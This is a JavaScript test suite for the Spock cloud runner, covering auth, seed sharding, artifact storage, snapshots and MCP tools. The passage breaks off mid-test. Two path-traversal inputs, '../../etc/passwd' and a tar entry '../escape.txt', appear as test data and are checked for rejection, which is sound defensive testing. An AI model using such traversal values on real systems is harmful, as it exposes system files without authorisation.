import assert from "node:assert/strict";
import { createHash } from "node:crypto";
import { mkdtempSync, readFileSync, rmSync, writeFileSync, existsSync } from "node:fs";
import { tmpdir } from "node:os";
import { join, resolve } from "node:path";
import { describe, it, after } from "node:test";

import {
  aggregateTestShards,
  constantTimeEqual,
  findPrimaryWasmArtifact,
  isSemanticFailure,
  isValidMaxMemory,
  matchesExpect,
  parseInstanceTypeOrThrow,
  partitionSeeds,
  resolveShardPoolTag,
  sha256Hex,
  verifyBearerAuth,
} from "../src/protocol.ts";
import { JobCoordinatorCore, sweepExpiredR2Artifacts } from "../src/coordinator.ts";
import { computeFindingDedupKey, validateTwoCommitPatches } from "../src/verifier.ts";
import { execFileSync } from "node:child_process";
import {
  isCasWriteSucceeded,
  MemoryKeystoneTable,
  SpockStorage,
  VALID_INSTANCE_TYPES,
} from "../src/storage.ts";
import { authenticateRequest } from "../src/auth.ts";
import { handleMcpRequest } from "../src/mcp.ts";

describe("protocol: auth and hashing", () => {
  it("verifies bearer tokens in constant time", () => {
    assert.equal(constantTimeEqual("secret-123", "secret-123"), true);
    assert.equal(constantTimeEqual("secret-123", "secret-124"), false);
    assert.equal(constantTimeEqual("secret-123", "secret"), false);

    const open = verifyBearerAuth(null, undefined);
    assert.deepEqual(open, { required: false, provided: false, valid: true });

    const missing = verifyBearerAuth(null, "tok-xyz");
    assert.deepEqual(missing, { required: true, provided: false, valid: false });

    const wrong = verifyBearerAuth("Bearer wrong", "tok-xyz");
    assert.deepEqual(wrong, { required: true, provided: true, valid: false });

    const ok = verifyBearerAuth("Bearer tok-xyz", "tok-xyz");
    assert.deepEqual(ok, { required: true, provided: true, valid: true });
  });

  it("computes sha256 hex matching Node crypto", async () => {
    const payload = new TextEncoder().encode("spock cloud content-addressed test");
    const web = await sha256Hex(payload);
    const node = createHash("sha256").update(payload).digest("hex");
    assert.equal(web, node);
    assert.equal(web.length, 64);
  });
});

describe("protocol: seed sharding and deterministic aggregation", () => {
  it("partitions seed ranges evenly and caps at maxInstances and seed count", () => {
    assert.deepEqual(partitionSeeds(0, 10, 4, 16), [
      { index: 0, seed_start: 0, seed_end: 3 },
      { index: 1, seed_start: 3, seed_end: 6 },
      { index: 2, seed_start: 6, seed_end: 8 },
      { index: 3, seed_start: 8, seed_end: 10 },
    ]);
    assert.deepEqual(partitionSeeds(10, 12, 8, 16), [
      { index: 0, seed_start: 10, seed_end: 11 },
      { index: 1, seed_start: 11, seed_end: 12 },
    ]);
    assert.equal(partitionSeeds(0, 100, 32, 8).length, 8);
    assert.equal(partitionSeeds(0, 100, 32, null).length, 32);
    assert.deepEqual(partitionSeeds(5, 5, 4, 16), []);
  });

  it("merges coverage by intersecting missing actions and fields across shards", () => {
    const req = {
      files: [{ path: "spec/a.spock", hash: "a".repeat(64) }],
      spec: "spec/a.spock",
      test_name: "t1",
      seed_start: 0,
      seed_end: 20,
      expect: "ok",
      coverage: "strict",
      single_seed: false,
    };

    const makeShard = (index, start, end, missingActions, missingFields) => ({
      seed_start: start,
      seed_end: end,
      elapsed_ms: 15,
      runner_id: `runner-${index}`,
      exit_code: missingActions.length > 0 ? 1 : 0,
      result: {
        spec: "spec/a.spock",
        name: "t1",
        model: "m",
        runtime: "wasm",
        entry: "a.wasm",
        mode: "dst",
        passed: missingActions.length === 0 && missingFields.length === 0,
        expected: "ok",
        actual: missingActions.length > 0 ? "coverage" : "ok",
        seeds_run: end - start,
        failed_seed: null,
        seconds: 0.015,
        seeds_per_sec: (end - start) / 0.015,
        actions_covered: 3 - missingActions.length,
        actions_total: 3,
        fields_covered: 2 - missingFields.length,
        fields_total: 2,
        missing_actions: missingActions,
        missing_fields: missingFields,
      },
    });

    // Shard 0 missed `release`, Shard 1 missed `renew` -> together 100% covered!
    const agg = aggregateTestShards(
      req,
      [
        makeShard(0, 0, 10, ["release"], ["expires_at"]),
        makeShard(1, 10, 20, ["renew"], ["holder"]),
      ],
      2,
      false,
      25,
    );

    assert.equal(agg.result.passed, true);
    assert.equal(agg.result.actual, "ok");
    assert.equal(agg.result.seeds_run, 20);
    assert.equal(agg.result.actions_covered, 3);
    assert.equal(agg.result.fields_covered, 2);
    assert.deepEqual(agg.result.missing_actions, []);
    assert.deepEqual(agg.result.missing_fields, []);
  });

  it("picks the lowest failed_seed deterministically across failing shards", () => {
    const req = {
      files: [{ path: "spec/a.spock", hash: "a".repeat(64) }],
      spec: "spec/a.spock",
      test_name: "buggy",
      seed_start: 0,
      seed_end: 40,
      expect: "ok",
      coverage: "strict",
      single_seed: false,
    };

    const failShard = (index, seed, detail) => ({
      seed_start: index * 10,
      seed_end: (index + 1) * 10,
      elapsed_ms: 20,
      runner_id: `runner-${index}`,
      exit_code: 1,
      result: {
        spec: "spec/a.spock",
        name: "buggy",
        model: "m",
        runtime: "wasm",
        entry: "a.wasm",
        mode: "dst",
        passed: false,
        expected: "ok",
        actual: "diverges",
        seeds_run: 4,
        failed_seed: seed,
        seconds: 0.02,
        seeds_per_sec: 200,
        actions_covered: 2,
        actions_total: 3,
        fields_covered: 1,
        fields_total: 2,
        missing_actions: ["release"],
        missing_fields: ["expires_at"],
        detail,
      },
    });

    const agg = aggregateTestShards(
      req,
      [failShard(2, 23, "trace-23"), failShard(0, 7, "trace-7")],
      4,
      true,
      30,
    );

    assert.equal(isSemanticFailure(agg.result), true);
    assert.equal(agg.result.passed, false);
    assert.equal(agg.result.failed_seed, 7);
    assert.equal(agg.result.detail, "trace-7");
    assert.equal(agg.result.replay, "spock test spec/a.spock --filter buggy --seed 7");
    assert.equal(agg.cloud.stopped_early, true);
  });

  it("validates instance_type allowlist and derives non-colliding wasm affinity pool tags", () => {
    assert.equal(parseInstanceTypeOrThrow(undefined, "standard-1", VALID_INSTANCE_TYPES), "standard-1");
    assert.equal(parseInstanceTypeOrThrow("standard-2", "standard-1", VALID_INSTANCE_TYPES), "standard-2");
    assert.throws(
      () => parseInstanceTypeOrThrow("mega-99", "standard-1", VALID_INSTANCE_TYPES),
      /invalid instance_type/,
    );

    const pyWasm = "a1b2c3d4".repeat(8);
    const rbWasm = "9f8e7d6c".repeat(8);
    const specHash = "11111111".repeat(8);
    const pyTag = resolveShardPoolTag(undefined, [
      { path: "spec.spock", hash: specHash },
      { path: "python.wasm", hash: pyWasm },
    ]);
    const rbTag = resolveShardPoolTag(undefined, [
      { path: "spec.spock", hash: specHash },
      { path: "ruby.wasm", hash: rbWasm },
    ]);
    assert.equal(pyTag, "w-a1b2c3d4-");
    assert.equal(rbTag, "w-9f8e7d6c-");
    assert.notEqual(pyTag, rbTag);
    assert.equal(resolveShardPoolTag("pilot_1", [{ path: "python.wasm", hash: pyWasm }]), "pilot_1-");

    // Non-.wasm WASM binary (e.g., Ruby's usr/local/bin/ruby with kind="wasm")
    const rubyNoExt = findPrimaryWasmArtifact([
      { path: "spec.spock", hash: specHash, kind: "spock" },
      { path: "usr/local/bin/ruby", hash: rbWasm, kind: "wasm" },
    ]);
    assert.equal(rubyNoExt?.hash, rbWasm);
    assert.equal(
      resolveShardPoolTag(undefined, [
        { path: "spec.spock", hash: specHash, kind: "spock" },
        { path: "usr/local/bin/ruby", hash: rbWasm, kind: "wasm" },
      ]),
      "w-9f8e7d6c-",
    );
  });

  it("matches Spock expect expressions", () => {
    assert.equal(matchesExpect("ok", "ok"), true);
    assert.equal(matchesExpect("diverges", "diverges"), true);
    assert.equal(matchesExpect("invariant", "invariant(State::valid)"), true);
    assert.equal(matchesExpect("invariant(valid)", "invariant(State::valid)"), true);
    assert.equal(matchesExpect("invariant(other)", "invariant(State::valid)"), false);
    assert.equal(matchesExpect("property(mono)", "property(State::mono)"), true);
  });
});

describe("runner HTTP server: live artifact sync, test sharding, check", async () => {
  const repoRoot = resolve(import.meta.dirname, "../..");
  const spockDebug = join(repoRoot, "target/debug/spock");
  const spockRelease = join(repoRoot, "target/release/spock");
  const spockBin = existsSync(spockDebug) ? spockDebug : existsSync(spockRelease) ? spockRelease : null;

  const tmp = mkdtempSync(join(tmpdir(), "spock-cloud-runner-test-"));
  process.env.SPOCK_ARTIFACT_DIR = join(tmp, "artifacts");
  process.env.SPOCK_WORK_DIR = join(tmp, "jobs");
  if (spockBin) {
    process.env.SPOCK_BIN = spockBin;
  }

  const { createRunnerServer } = await import("../runner/server.mjs");
  const server = createRunnerServer();
  await new Promise((resolveListen) => server.listen(0, "127.0.0.1", resolveListen));
  const { port } = server.address();
  const baseUrl = `http://127.0.0.1:${port}`;

  after(() => {
    server.close();
    rmSync(tmp, { recursive: true, force: true });
  });

  it("serves /health and rejects bad sha256 or path traversal", async () => {
    const h = await fetch(`${baseUrl}/health`).then((r) => r.json());
    assert.equal(h.ok, true);
    assert.ok(Array.isArray(h.runtimes));

    const badHash = "0".repeat(64);
    const mismatch = await fetch(`${baseUrl}/internal/artifacts/${badHash}`, {
      method: "PUT",
      body: "hello",
    });
    assert.equal(mismatch.status, 400);

    const payload = Buffer.from("hello world");
    const hash = createHash("sha256").update(payload).digest("hex");
    const put1 = await fetch(`${baseUrl}/internal/artifacts/${hash}`, {
      method: "PUT",
      body: payload,
    });
    assert.equal(put1.status, 200);
    const put1Json = await put1.json();
    assert.equal(put1Json.existed, false);

    // Second upload is idempotent (keeps existing file intact).
    const put2 = await fetch(`${baseUrl}/internal/artifacts/${hash}`, {
      method: "PUT",
      body: payload,
    });
    assert.equal((await put2.json()).existed, true);

    // Path traversal rejected.
    const trav = await fetch(`${baseUrl}/internal/check`, {
      method: "POST",
      headers: { "content-type": "application/json" },
      body: JSON.stringify({
        files: [{ path: "../../etc/passwd", hash }],
        paths: ["../../etc/passwd"],
      }),
    });
    assert.equal(trav.status, 400);
  });

  it("executes real spock check and sharded spock test when spock binary is built", async (t) => {
    if (!spockBin) {
      t.skip("spock binary not yet built");
      return;
    }

    const specSource = `
struct State {
    count: Int,
}

impl State {
    action init() -> State {
        State { count: 0 }
    }
    action inc(self) -> State {
        require self.count < 5;
        State { count: self.count + 1 }
    }
    action dec(self) -> State {
        require self.count > 0;
        State { count: self.count - 1 }
    }
    action next(self) -> State {
        any { self.inc(), self.dec() }
    }
    fn in_bounds(self) -> Bool {
        self.count >= 0 && self.count <= 5
    }
}

model counter {
    init = State::init;
    next = State::next;
    invariants = [State::in_bounds];
    deadlock = false;
}

test js_ok {
    model = counter;
    mode = dst;
    runtime = js;
    entry = "sim.mjs";
    seeds = 12;
    steps = 10;
    coverage = strict;
}
`;
    const simSource = `
export function run(ctx) {
  let count = 0;
  ctx.init({ count });
  for (let i = 0; i < ctx.steps; i++) {
    if (count < 5 && (count === 0 || ctx.chance(55))) {
      count += 1;
      ctx.step("inc", { count });
    } else if (count > 0) {
      count -= 1;
      ctx.step("dec", { count });
    }
  }
}
`;

    const upload = async (content) => {
      const buf = Buffer.from(content, "utf8");
      const hash = createHash("sha256").update(buf).digest("hex");
      const res = await fetch(`${baseUrl}/internal/artifacts/${hash}`, {
        method: "PUT",
        body: buf,
      });
      assert.equal(res.status, 200);
      return hash;
    };

    const specHash = await upload(specSource);
    const simHash = await upload(simSource);

    // 1. Real `spock check --json`
    const checkRes = await fetch(`${baseUrl}/internal/check`, {
      method: "POST",
      headers: { "content-type": "application/json" },
      body: JSON.stringify({
        files: [{ path: "spec/counter.spock", hash: specHash }],
        paths: ["spec/counter.spock"],
        json: true,
      }),
    }).then((r) => r.json());
    assert.equal(checkRes.exit_code, 0, checkRes.stderr);
    const checkJson = JSON.parse(checkRes.stdout.trim());
    assert.equal(checkJson.outcome.kind, "ok");

    // 2. Real sharded `spock test` across 2 shards
    const files = [
      { path: "spec/counter.spock", hash: specHash },
      { path: "sim.mjs", hash: simHash },
    ];
    const [s0, s1] = await Promise.all([
      fetch(`${baseUrl}/internal/test`, {
        method: "POST",
        headers: { "content-type": "application/json" },
        body: JSON.stringify({
          files,
          spec: "spec/counter.spock",
          test_name: "js_ok",
          seed_start: 0,
          seed_end: 6,
          steps: 10,
        }),
      }).then((r) => r.json()),
      fetch(`${baseUrl}/internal/test`, {
        method: "POST",
        headers: { "content-type": "application/json" },
        body: JSON.stringify({
          files,
          spec: "spec/counter.spock",
          test_name: "js_ok",
          seed_start: 6,
          seed_end: 12,
          steps: 10,
        }),
      }).then((r) => r.json()),
    ]);

    const merged = aggregateTestShards(
      {
        files,
        spec: "spec/counter.spock",
        test_name: "js_ok",
        seed_start: 0,
        seed_end: 12,
        expect: "ok",
        coverage: "strict",
        single_seed: false,
      },
      [s0, s1],
      2,
      false,
      50,
    );
    assert.equal(merged.result.passed, true);
    assert.equal(merged.result.seeds_run, 12);
    assert.equal(merged.result.actions_covered, 2);

    // 3. Snapshot store + capture endpoints (PUT/HEAD/check + real spock-dst-wasm precompile & state snapshot)
    const fakeSnapId = createHash("sha256").update("fake-snap").digest("hex");
    const putSnap = await fetch(`${baseUrl}/internal/snapshots/${fakeSnapId}`, {
      method: "PUT",
      body: new Uint8Array([1, 2, 3, 4]),
    });
    assert.equal(putSnap.status, 200);
    const headSnap = await fetch(`${baseUrl}/internal/snapshots/${fakeSnapId}`, { method: "HEAD" });
    assert.equal(headSnap.status, 200);
    const checkSnap = await fetch(`${baseUrl}/internal/snapshots/check`, {
      method: "POST",
      headers: { "content-type": "application/json" },
      body: JSON.stringify({ ids: [fakeSnapId, "0".repeat(64)] }),
    }).then((r) => r.json());
    assert.deepEqual(checkSnap.present, [fakeSnapId]);
    assert.deepEqual(checkSnap.missing, ["0".repeat(64)]);

    // 4. Tar bundle extraction (`extract: true`) + traversal rejection
    function makeTarEntry(name, content) {
      const data = Buffer.from(content, "utf8");
      const header = Buffer.alloc(512, 0);
      Buffer.from(name, "utf8").copy(header, 0, 0, Math.min(100, Buffer.byteLength(name)));
      Buffer.from("0000644\0").copy(header, 100);
      Buffer.from("0000000\0").copy(header, 108);
      Buffer.from("0000000\0").copy(header, 116);
      Buffer.from(data.length.toString(8).padStart(11, "0") + "\0").copy(header, 124);
      Buffer.from("00000000000\0").copy(header, 136);
      header.fill(0x20, 148, 156);
      header[156] = 48; // '0' regular file
      Buffer.from("ustar\0").copy(header, 257);
      Buffer.from("00").copy(header, 263);
      let cksum = 0;
      for (let i = 0; i < 512; i++) cksum += header[i];
      Buffer.from(cksum.toString(8).padStart(6, "0") + "\0 ").copy(header, 148);
      const pad = Buffer.alloc((512 - (data.length % 512)) % 512, 0);
      return Buffer.concat([header, data, pad]);
    }
    const tarBuf = Buffer.concat([
      makeTarEntry("bundled/counter.spock", specSource),
      Buffer.alloc(1024, 0),
    ]);
    const tarHash = createHash("sha256").update(tarBuf).digest("hex");
    const putTar = await fetch(`${baseUrl}/internal/artifacts/${tarHash}`, {
      method: "PUT",
      body: tarBuf,
    });
    assert.equal(putTar.status, 200);
    const bundledCheck = await fetch(`${baseUrl}/internal/check`, {
      method: "POST",
      headers: { "content-type": "application/json" },
      body: JSON.stringify({
        files: [{ path: ".", hash: tarHash, extract: true }],
        paths: ["bundled/counter.spock"],
        json: true,
      }),
    }).then((r) => r.json());
    assert.equal(bundledCheck.exit_code, 0, bundledCheck.stderr);

    // Malicious traversal inside tar must be rejected with 400
    const badTarBuf = Buffer.concat([makeTarEntry("../escape.txt", "nope"), Buffer.alloc(1024, 0)]);
    const badTarHash = createHash("sha256").update(badTarBuf).digest("hex");
    await fetch(`${baseUrl}/internal/artifacts/${badTarHash}`, { method: "PUT", body: badTarBuf });
    const badTarRes = await fetch(`${baseUrl}/internal/check`, {
      method: "POST",
      headers: { "content-type": "application/json" },
      body: JSON.stringify({
        files: [{ path: ".", hash: badTarHash, extract: true }],
        paths: ["spec.spock"],
      }),
    });
    assert.equal(badTarRes.status, 400);
  });

  it("captures cwasm and wasi-state snapshots via /internal/snapshots/capture wire protocol", async () => {
    const capDir = mkdtempSync(join(tmpdir(), "spock-cap-test-"));
    const mockDst = join(capDir, "mock-spock-dst-wasm");
    writeFileSync(
      mockDst,
      `#!/usr/bin/env node
const fs = require("node:fs");
const args = process.argv.slice(2);
if (args[0] === "--precompile") {
  const [, wasmPath, outPath] = args;
  const wasmBytes = fs.readFileSync(wasmPath);
  const out = Buffer.concat([Buffer.from("CWASM!"), wasmBytes]);
  fs.writeFileSync(outPath, out);
  console.log(JSON.stringify({ kind: "cwasm", cwasm_bytes: out.length }));
} else if (args[0] === "--snapshot-save") {
  const [, , outPath, seed, steps] = args;
  const out = Buffer.from("WASI_SNAP_V1");
  fs.writeFileSync(outPath, out);
  console.log(JSON.stringify({ kind: "wasi-state", seed: Number(seed), steps: Number(steps), memory_bytes: 65536 }));
} else {
  process.exit(2);
}
`,
      { mode: 0o755 },
    );

    const prevDst = process.env.SPOCK_DST_WASM_BIN;
    process.env.SPOCK_DST_WASM_BIN = mockDst;
    const mod = await import(`../runner/server.mjs?cap=${Date.now()}`);
    const srv = mod.createRunnerServer();
    await new Promise((r) => srv.listen(0, "127.0.0.1", r));
    const url = `http://127.0.0.1:${srv.address().port}`;
    try {
      const wasmBytes = Buffer.from([0x00, 0x61, 0x73, 0x6d, 0x0d, 0x00, 0x01, 0x00]);
      const wasmHash = createHash("sha256").update(wasmBytes).digest("hex");
      const putRes = await fetch(`${url}/internal/artifacts/${wasmHash}`, {
        method: "PUT",
        body: wasmBytes,
      });
      assert.equal(putRes.status, 200);

      // 1. Capture cwasm (also verifies fallback from wasm_hash -> files when files omitted)
      const cwasmRes = await fetch(`${url}/internal/snapshots/capture`, {
        method: "POST",
        headers: { "content-type": "application/json" },
        body: JSON.stringify({
          wasm_hash: wasmHash,
          wasm_path: "starling.wasm",
          kind: "cwasm",
        }),
      });
      assert.equal(cwasmRes.status, 200);
      const cwasmMeta = JSON.parse(cwasmRes.headers.get("x-spock-snapshot-meta") || "{}");
      assert.equal(cwasmMeta.kind, "cwasm");
      const cwasmBody = Buffer.from(await cwasmRes.arrayBuffer());
      assert.equal(cwasmBody.subarray(0, 6).toString("utf8"), "CWASM!");
      assert.equal(cwasmMeta.cwasm_bytes, cwasmBody.length);

      // 2. Capture wasi-state with explicit files array
      const snapRes = await fetch(`${url}/internal/snapshots/capture`, {
        method: "POST",
        headers: { "content-type": "application/json" },
        body: JSON.stringify({
          files: [{ path: "app.wasm", hash: wasmHash }],
          wasm_path: "app.wasm",
          wasm_hash: wasmHash,
          kind: "wasi-state",
          seed: 7,
          steps: 42,
        }),
      });
      assert.equal(snapRes.status, 200);
      const snapMeta = JSON.parse(snapRes.headers.get("x-spock-snapshot-meta") || "{}");
      assert.equal(snapMeta.seed, 7);
      assert.equal(snapMeta.steps, 42);
      assert.equal(Buffer.from(await snapRes.arrayBuffer()).toString("utf8"), "WASI_SNAP_V1");
    } finally {
      await new Promise((r) => srv.close(r));
      if (prevDst === undefined) delete process.env.SPOCK_DST_WASM_BIN;
      else process.env.SPOCK_DST_WASM_BIN = prevDst;
      rmSync(capDir, { recursive: true, force: true });
    }
  });
});

function makeMemoryStorage() {
  return new SpockStorage({
    artifacts: new MemoryKeystoneTable(),
    jobs: new MemoryKeystoneTable(),
    tokens: new MemoryKeystoneTable(),
    snapshots: new MemoryKeystoneTable(),
    config: new MemoryKeystoneTable(),
    campaigns: new MemoryKeystoneTable(),
    findings: new MemoryKeystoneTable(),
  });
}

describe("KeystoneDB storage: artifacts, jobs, logs, tokens, snapshots", () => {
  it("stores multi-chunk artifacts, jobs, logs, device tokens, and snapshot metadata", async () => {
    const storage = makeMemoryStorage();

    // Multi-chunk artifact (> 256 KiB)
    const big = new Uint8Array(300 * 1024);
    for (let i = 0; i < big.length; i++) big[i] = i & 0xff;
    const bigHash = await sha256Hex(big);
    await storage.putArtifact(bigHash, "wasm", "lease.wasm", big);
    assert.equal(await storage.hasArtifact(bigHash), true);
    const loaded = await storage.getArtifact(bigHash);
    assert.ok(loaded);
    assert.equal(loaded.byteLength, big.byteLength);
    assert.equal(await sha256Hex(loaded), bigHash);

    // R2-backed large artifact metadata with TTL
    const r2Hash = "d".repeat(64);
    const r2Saved = await storage.putArtifactR2Meta(
      r2Hash,
      "wasm",
      "ruby.wasm",
      33 * 1024 * 1024,
      `artifacts/${r2Hash}`,
      14 * 24 * 60 * 60 * 1000,
    );
    assert.equal(r2Saved.storage, "r2");
    assert.ok(typeof r2Saved.expiresAt === "number" && r2Saved.expiresAt > Date.now());
    assert.equal(await storage.hasArtifact(r2Hash), true);
    const r2Meta = await storage.getArtifactMeta(r2Hash);
    assert.equal(r2Meta?.storage, "r2");
    assert.equal(r2Meta?.r2Key, `artifacts/${r2Hash}`);
    assert.equal(r2Meta?.size, 33 * 1024 * 1024);
    assert.equal(r2Meta?.expiresAt, r2Saved.expiresAt);

    // Jobs + logs
    await storage.createJob({
      id: "job-test-1",
      kind: "test",
      user: "leo@example.com",
      spec: "spec/lease.spock",
      testName: "wasm_ok",
      shardsRequested: 4,
    });
    await storage.appendLog("job-test-1", "info", "router", "dispatched 4 shards");
    const running = await storage.listActiveJobs();
    assert.equal(running.length, 1);
    assert.equal(running[0].id, "job-test-1");

    await storage.finishJob("job-test-1", {
      status: "passed",
      shardsCompleted: 4,
      wallMs: 120,
      runnerIds: ["r0", "r1"],
      summary: "all shards passed",
    });
    assert.equal((await storage.listActiveJobs()).length, 0);
    const recent = await storage.listRecentJobs(10);
    assert.equal(recent.length, 1);
    assert.equal(recent[0].status, "passed");
    const logs = await storage.getJobLogs("job-test-1");
    assert.ok(logs.some((l) => l.message === "dispatched 4 shards"));

    // Job cancellation transitions running -> cancelled and removes from active index
    await storage.createJob({
      id: "job-cancel-1",
      kind: "test",
      user: "leo@example.com",
      spec: "spec/long.spock",
      testName: "deep_dst",
      shardsRequested: 8,
    });
    assert.equal((await storage.listActiveJobs()).length, 1);
    const cancelled = await storage.cancelJob("job-cancel-1", "pilot aborted");
    assert.equal(cancelled?.status, "cancelled");
    assert.equal(cancelled?.summary, "pilot aborted");
    assert.equal((await storage.listActiveJobs()).length, 0);
    const cancelLogs = await storage.getJobLogs("job-cancel-1");
    assert.ok(cancelLogs.some((l) => l.level === "warn" && l.message.includes("pilot aborted")));

    // Device tokens
    const rawTok = "spock_test_device_token_123";
    const tokHash = await sha256Hex(new TextEncoder().encode(rawTok));
    await storage.saveDeviceToken(tokHash, {
      id: "tok-1",
      user: "leo@example.com",
      deviceName: "laptop",
      createdAt: Date.now(),
      revoked: false,
    });
    const looked = await storage.lookupDeviceToken(tokHash);
    assert.ok(looked);
    assert.equal(looked.user, "leo@example.com");

    // Snapshot metadata + .cwasm index
    const wasmHash = "b".repeat(64);
    const cwasmId = "c".repeat(64);
    await storage.saveSnapshotMeta({
      id: cwasmId,
      kind: "cwasm",
      wasmHash,
      r2Key: `snapshots/${cwasmId}`,
      size: 69544,
      user: "leo@example.com",
      createdAt: Date.now(),
    });
    const foundCwasm = await storage.findCwasmSnapshot(wasmHash);
    assert.ok(foundCwasm);
    assert.equal(foundCwasm.id, cwasmId);
    const allSnaps = await storage.listSnapshots(10);
    assert.equal(allSnaps.length, 1);

    // Runner config (defaults to unlimited maxInstances = null, editable live in DB)
    const defCfg = await storage.getRunnerConfig();
    assert.equal(defCfg.maxInstances, null);
    assert.equal(defCfg.defaultShards, 4);
    assert.equal(defCfg.inactivityTimeoutMs, 300_000);
    const updatedCfg = await storage.updateRunnerConfig(
      { maxInstances: 64, defaultShards: 12, inactivityTimeoutMs: 600_000 },
      "alice@example.com",
    );
    assert.equal(updatedCfg.maxInstances, 64);
    assert.equal(updatedCfg.defaultShards, 12);
    assert.equal(updatedCfg.inactivityTimeoutMs, 600_000);
    const backToUnlimited = await storage.updateRunnerConfig({ maxInstances: null });
    assert.equal(backToUnlimited.maxInstances, null);
  });
});

describe("auth, admin panel, and remote MCP server", () => {
  it("enforces fail-closed auth on public hosts and accepts loopback or KeystoneDB device tokens", async () => {
    const storage = makeMemoryStorage();

    // Loopback allowed without credentials
    const localUrl = new URL("http://127.0.0.1:8787/health");
    const localAuth = await authenticateRequest(
      new Request(localUrl),
      {},
      localUrl,
      storage,
    );
    assert.equal(localAuth.authMode, "local-dev");

    // Non-loopback without ctx.access or Bearer fails closed (401)
    const publicUrl = new URL("https://spock.example.com/v1/test");
    await assert.rejects(
      () => authenticateRequest(new Request(publicUrl), {}, publicUrl, storage),
      (err) => err && err.status === 401,
    );

    // Native Cloudflare Access ctx.access works with ZERO secrets configured
    const accessAuth = await authenticateRequest(
      new Request(publicUrl),
      {},
      publicUrl,
      storage,
      {
        aud: "default-access-aud",
        async getIdentity() {
          return { email: "alice@example.com", name: "Alice" };
        },
      },
    );
    assert.equal(accessAuth.authMode, "cloudflare-access");
    assert.equal(accessAuth.user, "alice@example.com");

    // KeystoneDB device token authenticates
    const tok = "spock_device_abc";
    const tokHash = await sha256Hex(new TextEncoder().encode(tok));
    await storage.saveDeviceToken(tokHash, {
      id: "tok-2",
      user: "leo@cloudflare.com",
      deviceName: "cli",
      createdAt: Date.now(),
      revoked: false,
    });
    const tokAuth = await authenticateRequest(
      new Request(publicUrl, {
        headers: { authorization: `Bearer ${tok}` },
      }),
      {},
      publicUrl,
      storage,
    );
    assert.equal(tokAuth.authMode, "device-token");
    assert.equal(tokAuth.user, "leo@cloudflare.com");
  });

  it("reads and updates live runner config via MCP spock_cloud_config_{get,set}", async () => {
    const storage = makeMemoryStorage();
    const deps = {
      storage,
      user: "alice@example.com",
      version: "0.2.0",
      runtimes: ["wasm", "js"],
      runInlineCommand: async () => ({
        jobId: "j0",
        response: { exit_code: 0, stdout: '{"ok":true}', stderr: "", elapsed_ms: 5, runner_id: "r0" },
      }),
    };

    const setRes = await handleMcpRequest(
      new Request("http://127.0.0.1/mcp", {
        method: "POST",
        headers: { "content-type": "application/json" },
        body: JSON.stringify({
          jsonrpc: "2.0",
          id: 10,
          method: "tools/call",
          params: {
            name: "spock_cloud_config_set",
            arguments: { maxInstances: 32, inactivityTimeoutMs: 120_000 },
          },
        }),
      }),
      deps,
    ).then((r) => r.json());
    const setParsed = JSON.parse(setRes.result.content[0].text);
    assert.equal(setParsed.config.maxInstances, 32);
    assert.equal(setParsed.config.inactivityTimeoutMs, 120_000);

    const getRes = await handleMcpRequest(
      new Request("http://127.0.0.1/mcp", {
        method: "POST",
        headers: { "content-type": "application/json" },
        body: JSON.stringify({
          jsonrpc: "2.0",
          id: 11,
          method: "tools/call",
          params: { name: "spock_cloud_config_get", arguments: {} },
        }),
      }),
      deps,
    ).then((r) => r.json());
    const getParsed = JSON.parse(getRes.result.content[0].text);
    assert.equal(getParsed.config.maxInstances, 32);
  });

  it("handles Streamable HTTP MCP initialize, tools/list, and tools/call", async () => {
    const storage = makeMemoryStorage();
    const deps = {
      storage,
      user: "leo@example.com",
      version: "0.2.0",
      runtimes: ["wasm", "js"],
      listRepos: async () => [{ repo: "acme/demo", connected: true }],
      runInlineCommand: async () => ({
        jobId: "j0",
        response: { exit_code: 0, stdout: '{"ok":true}', stderr: "", elapsed_ms: 5, runner_id: "r0" },
      }),
    };

    const init = await handleMcpRequest(
      new Request("http://127.0.0.1/mcp", {
        method: "POST",
        headers: { "content-type": "application/json" },
        body: JSON.stringify({ jsonrpc: "2.0", id: 1, method: "initialize" }),
      }),
      deps,
    ).then((r) => r.json());
    assert.equal(init.result.serverInfo.name, "spock-cloud");

    const list = await handleMcpRequest(
      new Request("http://127.0.0.1/mcp", {
        method: "POST",
        headers: { "content-type": "application/json" },
        body: JSON.stringify({ jsonrpc: "2.0", id: 2, method: "tools/list" }),
      }),
      deps,
    ).then((r) => r.json());
    const toolNames = list.result.tools.map((t) => t.name);
    assert.ok(toolNames.includes("spock_cloud_status"));
    assert.ok(toolNames.includes("spock_cloud_snapshots"));
    assert.ok(toolNames.includes("spock_cloud_config_get"));
    assert.ok(toolNames.includes("spock_cloud_config_set"));
    for (const name of toolNames) {
      assert.ok(name.startsWith("spock_cloud_"), `operator tool ${name} must use spock_cloud_ prefix`);
    }

    const userList = await handleMcpRequest(
      new Request("http://127.0.0.1/mcp", {
        method: "POST",
        headers: { "content-type": "application/json" },
        body: JSON.stringify({ jsonrpc: "2.0", id: 20, method: "tools/list" }),
      }),
      { ...deps, scope: "user" },
    ).then((r) => r.json());
    const userToolNames = userList.result.tools.map((t) => t.name);
    assert.equal(userToolNames.length, 13);
    for (const name of userToolNames) {
      assert.ok(name.startsWith("spock_cloud_"), `user tool ${name} must use spock_cloud_ prefix`);
    }
    assert.ok(userToolNames.includes("spock_cloud_repos_list"));
    assert.ok(userToolNames.includes("spock_cloud_repo_connect"));
    assert.ok(!userToolNames.includes("spock_cloud_repo_scan"), "admin-only scan tool must be omitted from non-admin tools/list");
    assert.ok(userToolNames.includes("spock_cloud_finding_repro_prompt"));
    assert.ok(userToolNames.includes("spock_cloud_finding_acknowledge"));

    // Legacy unprefixed names still dispatch during the deprecation window.
    const aliasCall = await handleMcpRequest(
      new Request("http://127.0.0.1/mcp", {
        method: "POST",
        headers: { "content-type": "application/json" },
        body: JSON.stringify({
          jsonrpc: "2.0",
          id: 21,
          method: "tools/call",
          params: { name: "spock_repos_list", arguments: {} },
        }),
      }),
      deps,
    ).then((r) => r.json());
    const aliasRepos = JSON.parse(aliasCall.result.content[0].text);
    assert.equal(aliasRepos.count, 1);
    assert.equal(aliasRepos.repos[0].repo, "acme/demo");
    assert.match(aliasCall.result.content[1].text, /Deprecated MCP tool name "spock_repos_list"; use "spock_cloud_repos_list"/);

    const statusCall = await handleMcpRequest(
      new Request("http://127.0.0.1/mcp", {
        method: "POST",
        headers: { "content-type": "application/json" },
        body: JSON.stringify({
          jsonrpc: "2.0",
          id: 3,
          method: "tools/call",
          params: { name: "spock_cloud_status", arguments: {} },
        }),
      }),
      deps,
    ).then((r) => r.json());
    const parsed = JSON.parse(statusCall.result.content[0].text);
    assert.equal(parsed.ok, true);
